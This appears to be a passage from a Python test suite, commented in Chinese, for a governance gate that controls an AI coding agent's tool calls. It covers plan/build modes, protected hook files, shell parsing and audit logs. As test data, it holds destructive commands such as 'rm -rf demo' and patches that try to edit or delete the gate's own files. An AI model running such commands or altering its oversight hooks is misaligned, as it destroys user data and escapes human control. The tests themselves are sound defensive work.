        {"tool": "Bash", "tool_input": {"command": 'cmd /c "dir"'}}, mode="plan")
    eq(code, C.ALLOW, "cmd /c dir -> %s" % rule)
    for cmd in ('cmd /k "dir"', 'bash -c "sh -c pwd"', 'bash -lc "bash -c pwd"'):
        code, rule, _, _ = gate.decide(
            {"tool": "Bash", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))


@case("87 Codex 数组形式 command 归一后可判定")
def _():
    ev = {"tool": "Bash", "tool_input": {"command": ["bash", "-lc", "cat README.md"]}}
    eq(C.extract_command(ev), "bash -lc cat README.md", "归一")
    eq(gate.decide(ev, mode="plan")[0], C.ALLOW, "数组只读")
    ev2 = {"tool": "Bash", "tool_input": {"command": ["bash", "-lc", "rm x.txt"]}}
    eq(gate.decide(ev2, mode="plan")[0], C.DENY, "数组写")


@case("88 Codex 工具名映射：shell 类与只读类")
def _():
    eq(C.classify_tool("Bash", {}), "shell", "Bash")
    eq(C.classify_tool("shell", {}), "shell", "shell")
    eq(C.classify_tool("apply_patch", {}), "write", "apply_patch")
    eq(C.classify_tool("search_plugins", {}), "consult", "consult")
    eq(C.classify_tool("Agent", {}), "delegate", "delegate")
    for tool in ("Read", "update_plan", "view_image", "WebSearch"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (tool, rule))
    # WorkBuddy 非文件系统只读/展示工具在 plan 放行；写工具仍拒；委托类默认放行
    for tool in ("TaskCreate", "ViewImage", "present_files", "show_widget"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (tool, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "Write", "tool_input": {"path": "x.txt"}}, mode="plan")
    eq(code, C.DENY, "Write")
    eq(rule, "R-PLAN-WRITE", "Write rule")
    for tool in ("Agent", "subagent", "DeferExecuteTool", "SendMessage"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (tool, rule))
        # 委托类带只读 command 字段仍按委托放行（不误当 shell 拒）
        code, rule, _, _ = gate.decide(
            {"tool": tool, "tool_input": {"command": "git status"}}, mode="plan")
        eq(code, C.ALLOW, "%s+只读 command -> %s" % (tool, rule))
    for tool in ("mcp__x__y",):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (tool, rule))
        code, rule, _, _ = gate.decide(
            {"tool": tool, "tool_input": {"command": "git status"}}, mode="plan")
        eq(code, C.DENY, "%s+只读 command -> %s" % (tool, rule))
        eq(rule, "R-PLAN-UNKNOWN", "%s+只读 command 规则" % tool)
    # pi 内置工具名与入参字段（read/grep/find/ls/write/edit/bash/powershell + tool_search）：走同一规则
    for tool in ("read", "grep", "find", "ls", "tool_search"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {"path": "a.txt"}}, mode="plan")
        eq(code, C.ALLOW, "pi %s -> %s" % (tool, rule))
    for tool in ("write", "edit"):
        ev = {"tool": tool, "tool_input": {"path": str(WORK / "file.txt"), "content": "x"}}
        code, rule, _, _ = gate.decide(ev, mode="plan")
        eq(code, C.DENY, "pi %s plan" % tool)
        eq(rule, "R-PLAN-WRITE", "pi %s rule" % tool)
        code, rule, _, _ = gate.decide(ev, mode="build")
        eq(code, C.ALLOW, "pi %s build -> %s" % (tool, rule))
        prot = {"tool": tool, "tool_input": {"path": ".agov/hook/gate.py"}}
        code, rule, _, _ = gate.decide(prot, mode="build")
        eq(code, C.DENY, "pi %s 受保护" % tool)
        eq(rule, "R-PROTECTED", "pi %s 受保护规则" % tool)
    for tool in ("bash", "powershell"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {"command": "git status"}}, mode="plan")
        eq(code, C.ALLOW, "pi %s 只读 -> %s" % (tool, rule))
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {"command": "rm x.txt"}}, mode="plan")
        eq(code, C.DENY, "pi %s 写" % tool)
    code, rule, _, _ = gate.decide({"tool": "codemode", "tool_input": {}}, mode="plan")
    eq(code, C.DENY, "pi codemode")
    eq(rule, "R-PLAN-UNKNOWN", "pi codemode rule")


@case("89 mcp__ 与未知工具在 plan 仍拒（不为换宿主放松）")
def _():
    for tool in ("mcp__filesystem__write_file", "apply_patch_v2", "unknown_tool"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (tool, rule))


@case("90 apply_patch 在 plan 拒绝")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": {"input": "*** Begin Patch\n*** Update File: README.md\n"
                                   "@@\n-a\n+b\n*** End Patch"}}
    code, rule, _, _ = gate.decide(ev, mode="plan")
    eq(code, C.DENY, "code")
    eq(rule, "R-PLAN-WRITE", "rule")


@case("91 apply_patch 在 build 写受保护路径拒绝")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": {"patch": "*** Begin Patch\n*** Update File: .agov/hook/gate.py\n"
                                  "@@\n-a\n+b\n*** End Patch"}}
    code, rule, _, _ = gate.decide(ev, mode="build")
    eq(code, C.DENY, "code")
    eq(rule, "R-PROTECTED", "rule")


@case("92 apply_patch 在 build 写普通文件放行")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": {"input": "*** Begin Patch\n*** Add File: .agov/docs/notes.md\n"
                                   "+x\n*** End Patch"}}
    eq(gate.decide(ev, mode="build")[0], C.ALLOW, "普通文件")


@case("93 apply_patch 删除受保护路径拒绝")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": {"input": "*** Begin Patch\n*** Delete File: .agov/hook/fs_guard.py\n"
                                   "*** End Patch"}}
    code, rule, _, _ = gate.decide(ev, mode="build")
    eq(code, C.DENY, "code")
    eq(rule, "R-PROTECTED", "rule")


@case("94 apply_patch 的 Move to 目标同样受保护判定")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": {"input": "*** Begin Patch\n*** Update File: notes.md\n"
                                   "*** Move to: .agov/hook/_common.py\n*** End Patch"}}
    code, rule, _, _ = gate.decide(ev, mode="build")
    eq(code, C.DENY, "code")
    eq(rule, "R-PROTECTED", "rule")
    eq(C.patch_paths(ev), ["notes.md", ".agov/hook/_common.py"], "目标提取")


@case("95 非补丁工具/非补丁文本不误当补丁目标")
def _():
    ev = {"tool": "Write",
          "tool_input": {"file_path": "notes.md",
                         "content": "*** Begin Patch\n*** Add File: .agov/hook/x.py\n*** End Patch"}}
    eq(C.patch_paths(ev), [], "Write 不算补丁工具")
    eq(gate.decide(ev, mode="build")[0], C.ALLOW, "写一个补丁文件不该被拒")
    eq(C.patch_paths({"tool": "apply_patch", "tool_input": {"input": "not a patch"}}), [],
       "非补丁正文")


@case("96 tool_input 为裸字符串的补丁也能识别")
def _():
    ev = {"tool": "apply_patch",
          "tool_input": "*** Begin Patch\n*** Update File: .agov/hook/gate.py\n*** End Patch"}
    eq(C.patch_paths(ev), [".agov/hook/gate.py"], "裸字符串")
    code, rule, _, _ = gate.decide(ev, mode="build")
    eq(code, C.DENY, "code")
    eq(rule, "R-PROTECTED", "rule")


@case("97 同一账本并发登记编号唯一，同时关闭只成功一次")
def _():
    with tempfile.TemporaryDirectory() as tmp, patch.object(C, "state_dir", return_value=Path(tmp)):
        barrier = Barrier(8)

        def add(i):
            barrier.wait(timeout=10)
            return pending.add_item("todo", str(i))["id"]

        def close(_):
            try:
                pending.resolve_item("P-001", "T-001")
                return 1
            except ValueError as exc:
                if "未找到打开状态" not in str(exc):
                    raise
                return 0

        with ThreadPoolExecutor(max_workers=8) as pool:
            ids = list(pool.map(add, range(16)))
            eq(len(set(ids)), 16)
            eq(sum(pool.map(close, range(4))), 1)
        eq(len(pending.open_items()), 15)


@case("98 账本末行缺换行可继续写，重号和坏行可见且阻止追加")
def _():
    with tempfile.TemporaryDirectory() as tmp, patch.object(C, "state_dir", return_value=Path(tmp)):
        path = Path(tmp) / pending.PENDING_NAME
        pending.add_item("todo", "旧记录")
        line = path.read_bytes().rstrip()
        path.write_bytes(line)
        eq(pending.add_item("todo", "新记录")["id"], "P-002")
        eq(len(pending.open_items()), 2)
        for bad in (line, b"{"):
            body = line + b"\n" + bad
            path.write_bytes(body)
            eq("异常" in mode._pending_summary(), True)
            try:
                pending.add_item("todo", "不能静默丢数据")
            except ValueError:
                pass
            else:
                raise AssertionError("损坏账本不应继续取号")
            eq(path.read_bytes(), body)


@case("99 补丁 command 字段按实际目标检查，教学正文不误触命令守卫")
def _():
    text = ("*** Begin Patch\n*** Update File: AGENTS.md\n@@\n"
            "+.agov/hook/mode.py\n+pip install foo\n+rm -rf demo\n*** End Patch")
    for key in ("command", "cmd", "input"):
        ev = {"tool": "apply_patch", "tool_input": {key: text}}
        eq(gate.decide(ev, mode="build")[0], C.ALLOW)
        eq(gate.decide(ev, mode="plan")[0], C.DENY)
        ev["tool_input"][key] = text.replace("AGENTS.md", ".agov/hook/mode.py")
        eq(gate.decide(ev, mode="build")[1], "R-PROTECTED")
    eq(C.extract_command({"tool": "shell", "command": text}), text)


@case("100 补丁移动、删除、混合命令和未知目标保持拒绝")
def _():
    for body in ("*** Delete File: *.md", "*** Delete File: .agov/docs",
                 "*** Update File: x\n*** Move to: .agov/hook/y",
                 "*** Add File: x\n+x\n*** Update File: .agov/hook/y", "bad"):
        ev = {"tool": "apply_patch", "command": "*** Begin Patch\n%s\n*** End Patch" % body}
        eq(gate.decide(ev, mode="build")[0], C.DENY, body)
    ev = {"tool": "apply_patch", "tool_input": {"command": "git status",
          "input": "*** Begin Patch\n*** Add File: x\n+x\n*** End Patch"}}
    eq(gate.decide(ev, mode="build")[0], C.DENY)


@case("101 Windows 只读 UTF-8 参数与控制台赋值、写入、未知参数分流")
def _():
    def decide(cmd):
        return gate.decide({"tool": "shell", "command": cmd}, mode="plan")
    for flag in ("-X utf8", "-Xutf8"):
        eq(decide("py -3 %s .agov/hook/pending.py list" % flag)[0], C.ALLOW)
        eq(decide("python %s .agov/docs/ai_doc.py --read-only brief --task 导入" % flag)[0], C.ALLOW)
        eq(decide("python %s .agov/docs/ai_doc.py new --title x" % flag)[0], C.DENY)
    eq(decide("python -X unknown .agov/hook/pending.py list")[0], C.DENY)
    eq(decide("Get-Content -Encoding UTF8 README.md")[0], C.ALLOW)
    result = decide("[Console]::OutputEncoding = [Text.Encoding]::UTF8; Get-Content README.md")
    eq(result[0], C.DENY)
    eq("Get-Content -Encoding UTF8" in result[3], True, result[3])


@case("102 末词标记不受长日志/问句/否定影响")
def _():
    log = "which file can I move to here?\n" * 300
    for marker in (" do", " /do"):
        for ok_msg in ("请修复这个问题。", "只看日志。", "请修复 page.py 的 bug。",
                       "不要", "What should I", "修复这个问题吗", "请不要修改",
                       '“' + "执行", "'''" + "继续", chr(96) * 3 + "\n修复"):
            eq(mode.classify(log + ok_msg + marker), "build", ok_msg[-22:])


@case("103 消息槽证据与固定上下文预算，消息原文不入槽")
def _():
    payload = json.dumps({"session_id": "probe", "prompt": "private sample do"})
    with patch.dict(os.environ, AGENT_GOVERNANCE_HOST="1"), patch.object(sys, "stdin", io.StringIO(payload)):
        with contextlib.redirect_stdout(io.StringIO()):
            mode.cmd_set(argparse.Namespace(msg=None, stdin_json=True))
    slot = C.load_mode("probe")
    eq("private" in str(slot), False)
    eq("已观察到" in doctor.prompt_evidence([slot], slot["ts"], 10), True)
    eq("窗口外" in doctor.prompt_evidence([slot], slot["ts"] + 700, 10), True)
    eq("未确认" in doctor.prompt_evidence([{"ts": 5}], 10, 10), True)
    for name in ("plan", "build"):
        eq(len(mode.render_context(name)) <= 420, True)
    fake = TMP / "brief-max-default"
    exp = fake / ".agov" / "docs" / "export"
    exp.mkdir(parents=True, exist_ok=True)
    (exp / "00-索引.md").write_text(
        "## 待办\n- [T-001](T-001.md) " + "长" * 600 + "\n", encoding="utf-8")
    eq(len(mode._brief_summary(fake)), C.limit("brief_max"), "brief 默认上限截断")
    eq(C.limit("brief_max"), 400, "brief 默认 400")


@case("104 进程探测失败保留待确认，探活恢复可正常关闭")
def _():
    proc_guard._save([])
    proc_guard.record("npm run dev", 123)
    with patch.object(proc_guard, "_alive", return_value=None):
        item = proc_guard.pending()[0]
        eq(item["status"], "running")
        eq(item["needs_confirm"], True)
        eq(proc_guard.clear_scope(exited=True), 0)
    with patch.object(proc_guard, "_alive", return_value=False):
        eq(proc_guard.pending()[0]["status"], "exited")
        eq(proc_guard.clear_scope(exited=True), 1)


@case("105 极简判定边界与 explain 原因码")
def _():
    eq(mode.classify("帮我改这个 do"), "build", "既有")
    eq(mode.classify("优化。do"), "build", "既有")
    eq(mode.classify_detail("请你收尾。 do"), ("build", "ok"), "原因码 ok")
    eq(mode.classify_detail("do。"), ("plan", "no-marker"), "原因码 no-marker")
    eq(mode.classify_detail(""), ("plan", "empty"), "原因码 empty")
    eq(mode.classify("do。"), "plan", "句读结尾非标记")
    eq(mode.classify("Do"), "plan", "大小写敏感")
    eq(mode.classify("看看能不能找到问题 do"), "build", "否定词不拦截")
    eq(mode.classify("本轮不改代码 do"), "build", "范围限定不拦截")
    eq(mode.classify("不要 do"), "build", "do 只是开关")
    eq(mode.classify("What should I do"), "build", "英文问句不再拦截")
    eq(mode.classify("```\ndo\n```"), "plan", "末尾不是标记")
    eq(mode.classify("修复 don't 的问题 do"), "build", "英文否定不拦截")
    eq(mode.classify("todo"), "plan", "todo 不是末词 do")
    eq(mode.classify("undo"), "plan", "undo 不是末词 do")
    eq(mode.classify("请改。do"), "build", "句读后 do 仍生效")
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode.cmd_explain(argparse.Namespace(message="请你收尾。 do"))
    if "build（ok）" not in out.getvalue():
        raise AssertionError("explain 输出异常：%s" % out.getvalue())
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode.cmd_explain(argparse.Namespace(message="'未闭合 do"))
    if "build（ok）" not in out.getvalue():
        raise AssertionError("explain 未闭合不再拦截：%s" % out.getvalue())
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode.cmd_explain(argparse.Namespace(message="帮我看看"))
    if "plan（no-marker）" not in out.getvalue():
        raise AssertionError("explain 无标记原因异常：%s" % out.getvalue())
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'py -3 .agov/hook/mode.py explain "x"'}}, mode="plan")
    eq(code, C.ALLOW, "plan 下 explain 应放行：%s" % rule)
    eq(gate.decide({"tool": "shell", "command": "py -3 tools/check_consistency.py"},
                   mode="plan")[0], C.ALLOW, "plan 下一致性校验只读放行")
    eq(gate.decide({"tool": "shell", "command": "py -3 tools/ci.py"},
                   mode="plan")[0], C.DENY, "plan 下 ci.py 非只读仍拒")


@case("106 注入分层：按消息触发改动契约与外搜提醒，build 与默认全量兜底")
def _():
    pfile = TMP / pending.PENDING_NAME
    if pfile.exists():
        pfile.unlink()

    def ctx_for(text):
        orig_b, orig_t = mode._brief_summary, mode._trigger_summary
        mode._brief_summary = lambda root=None: ""
        mode._trigger_summary = lambda root=None: ""
        C.clear_modes()
        old = sys.stdin
        try:
            sys.stdin = io.StringIO(json.dumps({"prompt": text, "session_id": "s-106"}))
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                mode.cmd_set(argparse.Namespace(
                    msg=None, stdin_json=True, allow_download=False,
                    revoke_download=False))
            raw = out.getvalue().strip()
            return json.loads(raw)["hookSpecificOutput"]["additionalContext"]
        finally:
            sys.stdin = old
            mode._brief_summary, mode._trigger_summary = orig_b, orig_t
            C.clear_modes()

    ctx = ctx_for("看看这个文件")
    if "结构判定" in ctx or "外搜" in ctx:
        raise AssertionError("纯问答 plan 轮应省略改动契约与外搜提醒：%s" % ctx)
    if "问答确认≠授权" not in ctx or "验证档" not in ctx:
        raise AssertionError("plan 基础契约不应省略：%s" % ctx)
    if "宿主默认模式不参与判定" not in ctx or "… do" not in ctx:
        raise AssertionError("判定头应说明宿主模式不参与判定并引导 ... do 授权：%s" % ctx)

    ctx = ctx_for("帮我改 classify")
    if "结构判定" not in ctx or "外搜" in ctx:
        raise AssertionError("改动类消息应注入结构判定且不注入外搜：%s" % ctx)
    ctx = ctx_for("看看 .ai/tools/entity-editor.html 是什么")
    if "结构判定" not in ctx:
        raise AssertionError("路径/文件类型命中应视为改动类：%s" % ctx)
    ctx = ctx_for("背景说明" * 80 + " 最后请改 entity-editor.html")
    if "结构判定" not in ctx:
        raise AssertionError("长消息后文出现改动指令也应全文命中：%s" % ctx[:120])
    ctx = ctx_for("查一下最新版本")
    if "外搜" not in ctx or "结构判定" in ctx:
        raise AssertionError("检索类消息应注入外搜提醒：%s" % ctx)
    ctx = ctx_for("修复这个 bug。do")
    if "结构判定" not in ctx or "外搜" not in ctx or "happy path" not in ctx:
        raise AssertionError("build 轮应恒全量注入：%s" % ctx)
    ctx = ctx_for("日志 can't\n请你收尾。 do")
    if "结构判定" not in ctx or "判定原因" in ctx:
        raise AssertionError("修复后独立行 build 不应给误拒原因：%s" % ctx)
    ctx = ctx_for("帮我看看")
    if "判定原因" in ctx:
        raise AssertionError("无标记不再注入判定原因：%s" % ctx)
    for m in ("plan", "build"):
        if len(mode.render_context(m)) > 420:
            raise AssertionError("默认全量注入仍应 ≤420：%d" % len(mode.render_context(m)))
    ctx = ctx_for("看看这个文件")
    if "授权来源" not in ctx or "问答回复不授予写权限" not in ctx:
        raise AssertionError("注入应显示授权来源与问答不授权提示：%s" % ctx)


@case("107 doctor 宿主覆盖提醒按宿主配置输出")
def _():
    with tempfile.TemporaryDirectory() as directory:
        root = Path(directory)
        wb_cfg = root / "wb-empty"
        with patch.dict(os.environ, {"WORKBUDDY_CONFIG_DIR": str(wb_cfg)}):
            eq(doctor.host_coverage(root), [], "无宿主配置应为空")
            (root / ".trae").mkdir()
            (root / ".trae" / "hooks.json").write_text("{}", encoding="utf-8")
            notes = doctor.host_coverage(root)
            if len(notes) != 1 or "DeleteFile" not in notes[0]:
                raise AssertionError("Trae 覆盖提醒异常：%r" % notes)
            (root / ".codex").mkdir()
            (root / ".codex" / "hooks.json").write_text("{}", encoding="utf-8")
            notes = doctor.host_coverage(root)
            if len(notes) != 2 or "apply_patch" not in notes[1]:
                raise AssertionError("Codex 覆盖提醒异常：%r" % notes)
            (root / ".codebuddy").mkdir()
            (root / ".codebuddy" / "settings.json").write_text("{}", encoding="utf-8")
            notes = doctor.host_coverage(root)
            if len(notes) != 3 or "WorkBuddy" not in notes[2]:
                raise AssertionError("WorkBuddy 覆盖提醒异常：%r" % notes)
            (root / ".pi" / "extensions").mkdir(parents=True)
            (root / ".pi" / "extensions" / "agent-governance.ts").write_text(
                "// pi extension", encoding="utf-8")
            notes = doctor.host_coverage(root)
            if len(notes) != 4 or "pi" not in notes[3] or ".pi/extensions" not in notes[3]:
                raise AssertionError("pi 覆盖提醒异常：%r" % notes)
            wb_cfg.mkdir()
            (wb_cfg / "settings.json").write_text(
                '{"hooks": {"PreToolUse": [{"command": "python gate.py"}]}}',
                encoding="utf-8")
            other = root / "repo-user-only"
            other.mkdir()
            notes = doctor.host_coverage(other)
            if len(notes) != 1 or "WorkBuddy" not in notes[0] or "用户级 settings.json" not in notes[0]:
                raise AssertionError("WorkBuddy 用户级 settings 命中异常：%r" % notes)
            # 事件覆盖矩阵：Trae 模板缺 SubagentStart/PostToolUse；缺失项明确列出
            rows = {r["host"]: r for r in doctor.host_event_matrix(root)}
            eq(set(rows), {"trae", "codex", "workbuddy", "pi"}, "事件覆盖矩阵四宿主")
            for miss in ("SubagentStart", "PostToolUse"):
                if miss not in rows["trae"].get("missing", []):
                    raise AssertionError("Trae 事件矩阵应标缺 %s：%r" % (miss, rows["trae"]))
            if "PreToolUse" not in rows["workbuddy"].get("events", []):
                raise AssertionError("WorkBuddy 事件覆盖未读到 PreToolUse：%r" % rows["workbuddy"])
            trust_row, load_row = doctor.trust_and_loading(root, root / "no-state")
            eq(len(trust_row), 4, "信任状态四宿主")
            eq(len(load_row), 4, "扩展加载四宿主")
            if not all("未知" in x["status"] or "未配置" in x["status"] for x in trust_row):
                raise AssertionError("无法探测的信任状态应写未知：%r" % trust_row)

    event = {"session_id": "host-session", "turn_id": "turn", "tool_use_id": "call",
             "hook_event_name": "PreToolUse", "tool_name": "Bash"}
    eq(C.codex_scope(event, "PreToolUse"), ("codex:host-session", "turn"))
    # 四宿主多代理血缘矩阵：pi/workbuddy 已实测；其余标待探针，不推断（D-065/T-053/T-056）
    matrix = {h: st for h, st, _ in doctor.multiagent_matrix()}
    eq(set(matrix), {"pi", "codex", "workbuddy", "trae"}, "矩阵覆盖四宿主")
    eq(matrix.get("pi"), "已实测", "pi 已实测")
    eq(matrix.get("workbuddy"), "已实测", "workbuddy 已实测")
    for host in ("codex", "trae"):
        eq(matrix.get(host), "待探针", "%s 待探针" % host)
    eq(C.codex_scope({**event, "turn_id": ""}, "PreToolUse"), ("", ""))
    with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "codex"}):
        first = C.event_metadata(event, "policy")
        seen = doctor.host_runtime.observation({**event, "tool_response": {"exit_code": 1}}, "PostToolUse")
        request = doctor.host_runtime.observation({**event, "tool_use_id": ""}, "PermissionRequest")
        evidence = doctor.host_runtime.diagnostics([
            {"decision": "allow", "rule": "", "runtime": first}, request, seen])
        eq(evidence["calls"][0]["policy"]["decision"], "allow")
        eq(evidence["calls"][0]["execution"]["exit_code"], 1)
        eq(evidence["calls"][0]["approval"], None)
        eq(evidence["unlinked"][0]["approval"], "requested")

    wb_event = {"session_id": "wb-session", "hook_event_name": "PreToolUse",
                "tool_name": "Write", "call_id": "call-1"}
    with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "workbuddy"}):
        eq(C.workbuddy_scope(wb_event, "PreToolUse"), ("workbuddy:wb-session", ""))
        eq(C.workbuddy_scope({**wb_event, "session_id": ""}, "PreToolUse"), ("", ""))
        eq(C.workbuddy_scope({**wb_event, "hook_event_name": "UserPromptSubmit"},
                             "PreToolUse"), ("", ""))
        meta = C.event_metadata(wb_event, "policy")
        eq(meta["adapter"], "workbuddy", "adapter")
        if not meta.get("call"):
            raise AssertionError("workbuddy call 不应为空：%r" % meta)
        eq(meta.get("turn"), None, "workbuddy 无 turn")
        eq(doctor.host_runtime.observation(wb_event, "PostToolUse")["runtime"]["adapter"],
           "workbuddy", "observe adapter")
        with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "trae"}):
            eq(C.host_adapter(), "trae", "Trae adapter")
            trae_meta = C.event_metadata(wb_event, "policy")
            eq(trae_meta["adapter"], "trae", "trae 元数据")
            if not trae_meta.get("call"):
                raise AssertionError("Trae 有 session_id+tool_use_id 应关联 call：%r" % trae_meta)
            eq(trae_meta.get("tool_use_id"), "call-1", "Trae tool_use_id 记录")
            # 字段缺失不误报：无 tool_use_id 时 call 为空且不异常
            missing_meta = C.event_metadata({"session_id": "s-only"}, "policy")
            eq(missing_meta.get("call"), None, "缺 tool_use_id 不关联")
            full_meta = C.event_metadata({**wb_event, "agent_id": "a-1", "agent_type": "subagent",
                                          "hook_event_name": "PreToolUse"}, "policy")
            eq(full_meta.get("agent_id"), "a-1", "记录 agent_id")
            eq(full_meta.get("agent_type"), "subagent", "记录 agent_type")
            eq(full_meta.get("hook_event"), "PreToolUse", "记录 hook_event")
        with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "pi"}):
            eq(C.host_adapter(), "pi", "pi adapter")
            pi_meta = C.event_metadata(wb_event, "policy")
            eq(pi_meta["adapter"], "pi", "pi 元数据")
            eq(pi_meta.get("turn"), None, "pi 无 turn")
        with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "unknown"}):
            eq(C.host_adapter(), "legacy", "未声明宿主按 legacy")
        # effective_slot：会话槽 vs manual 槽边界
        C.clear_modes()
        eq(C.effective_slot("s-none"), ({}, "none"), "两侧无槽")
        C.save_mode({"mode": "plan", "msg_sha": "m", "ts": 10.0,
                     "session_id": C.MANUAL_SESSION}, C.MANUAL_SESSION)
        eq(C.effective_slot("s-none")[1], "manual", "仅 manual")
        C.save_mode({"mode": "build", "msg_sha": "s", "ts": 20.0,
                     "session_id": "s-slot"}, "s-slot")
        eq(C.effective_slot("s-slot")[1], "slot", "会话槽较新")
        C.save_mode({"mode": "plan", "msg_sha": "m2", "ts": 30.0,
                     "session_id": C.MANUAL_SESSION}, C.MANUAL_SESSION)
        eq(C.effective_slot("s-slot")[1], "manual", "会话槽旧于 manual")
        C.clear_modes()

        old = sys.stdin
        try:
            def send(payload):
                sys.stdin = io.StringIO(json.dumps(payload))
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    rc = mode.cmd_set(argparse.Namespace(
                        msg=None, stdin_json=True, allow_download=False,
                        revoke_download=False))
                return rc, out.getvalue()

            rc, _ = send({"session_id": "wb-int-107", "prompt": "帮我改这个 do",
                          "hook_event_name": "UserPromptSubmit"})
            eq(rc, C.ALLOW, "do 消息")
            eq(C.load_mode("workbuddy:wb-int-107").get("mode"), "build", "build 槽")
            rc, out = send({"session_id": "wb-int-107", "prompt": "继续",
                            "hook_event_name": "UserPromptSubmit",
                            "is_internal_continuation": True})
            eq(rc, C.ALLOW, "内部续跑")
            eq(out, "", "内部续跑不输出上下文")
            eq(C.load_mode("workbuddy:wb-int-107").get("mode"), "build", "槽未被改写")

            # pi：会话级槽用 session_id 原样入槽，下一条用户消息重判（同 Trae）
            with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1",
                                         "AGENT_GOVERNANCE_ADAPTER": "pi"}):
                rc, _ = send({"session_id": "pi-107", "prompt": "帮我改这个 do",
                              "hook_event_name": "UserPromptSubmit"})
                eq(rc, C.ALLOW, "pi do 消息")
                eq(C.load_mode("pi-107").get("mode"), "build", "pi 会话槽 build")
                rc, out = send({"session_id": "pi-107", "prompt": "继续",
                                "hook_event_name": "UserPromptSubmit"})
                eq(C.load_mode("pi-107").get("mode"), "plan", "pi 下一条消息重判")
                if "agov 判定：plan" not in out:
                    raise AssertionError("pi 消息未输出 plan 上下文：%r" % out[:120])

            # 人工终端通配槽（manual）对 WorkBuddy 生效（gate.main 分支）
            C.save_mode({"mode": "build", "msg_sha": "manual", "ts": time.time(),
                         "session_id": C.MANUAL_SESSION, "authorized_download": False},
                        C.MANUAL_SESSION)
            env = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1",
                       AGENT_GOVERNANCE_ADAPTER="workbuddy", PYTHONUTF8="1")
            proc = subprocess.run(
                [sys.executable, str(HERE / "gate.py")],
                input=json.dumps({"session_id": "wb-manual-107",
                                  "hook_event_name": "PreToolUse",
                                  "tool_name": "Write",
                                  "tool_input": {"file_path": "x.txt"}}),
                capture_output=True, text=True, encoding="utf-8", errors="replace", env=env)
            eq(proc.returncode, C.ALLOW, "manual 槽对 WorkBuddy 生效：%s" % proc.stderr)
            last_wb = json.loads((TMP / C.AUDIT_NAME).read_text(
                encoding="utf-8").strip().splitlines()[-1])
            eq(last_wb.get("auth", {}).get("source"), "manual", "audit auth 来源")
        finally:
            sys.stdin = old
            C.clear_modes()

        # legacy/Trae 宿主：有 mode.py 会话槽时 auth.source=slot 且带 msg_sha/slot_ts
        C.clear_modes()
        C.save_mode({"mode": "build", "msg_sha": "abc", "ts": time.time(),
                     "session_id": "legacy-107", "host_prompt": True,
                     "authorized_download": False}, "legacy-107")
        env_legacy = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1",
                          PYTHONUTF8="1")
        env_legacy.pop("AGENT_GOVERNANCE_ADAPTER", None)
        proc = subprocess.run(
            [sys.executable, str(HERE / "gate.py")],
            input=json.dumps({"session_id": "legacy-107",
                              "hook_event_name": "PreToolUse",
                              "tool_name": "Write",
                              "tool_input": {"file_path": "x.txt"}}),
            capture_output=True, text=True, encoding="utf-8", errors="replace", env=env_legacy)
        eq(proc.returncode, C.ALLOW, "legacy 会话槽生效：%s" % proc.stderr)
        last_legacy = json.loads((TMP / C.AUDIT_NAME).read_text(
            encoding="utf-8").strip().splitlines()[-1])
        auth_legacy = last_legacy.get("auth") or {}
        eq(auth_legacy.get("source"), "slot", "legacy auth 来源应为 slot")
        eq(auth_legacy.get("adapter"), "legacy", "legacy adapter")
        if auth_legacy.get("msg_sha") != "abc" or not auth_legacy.get("slot_ts"):
            raise AssertionError("legacy auth 缺 msg_sha/slot_ts：%r" % auth_legacy)
        # 手工 --mode 强制：source 仍记真实槽证据，另带 override
        C.clear_modes()
        env_manual = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), PYTHONUTF8="1")
        env_manual.pop("AGENT_GOVERNANCE_HOST", None)
        proc = subprocess.run(
            [sys.executable, str(HERE / "gate.py"), "--mode", "build"],
            input=json.dumps({"session_id": "manual-107",
                              "hook_event_name": "PreToolUse",
                              "tool_name": "Write",
                              "tool_input": {"file_path": "x.txt"}}),
            capture_output=True, text=True, encoding="utf-8", errors="replace", env=env_manual)
        eq(proc.returncode, C.ALLOW, "手工 --mode 强制生效：%s" % proc.stderr)
        last_manual = json.loads((TMP / C.AUDIT_NAME).read_text(
            encoding="utf-8").strip().splitlines()[-1])
        eq((last_manual.get("auth") or {}).get("override"), True, "手工强制带 override")
        eq((last_manual.get("auth") or {}).get("source"), "none", "手工强制记真实槽来源")

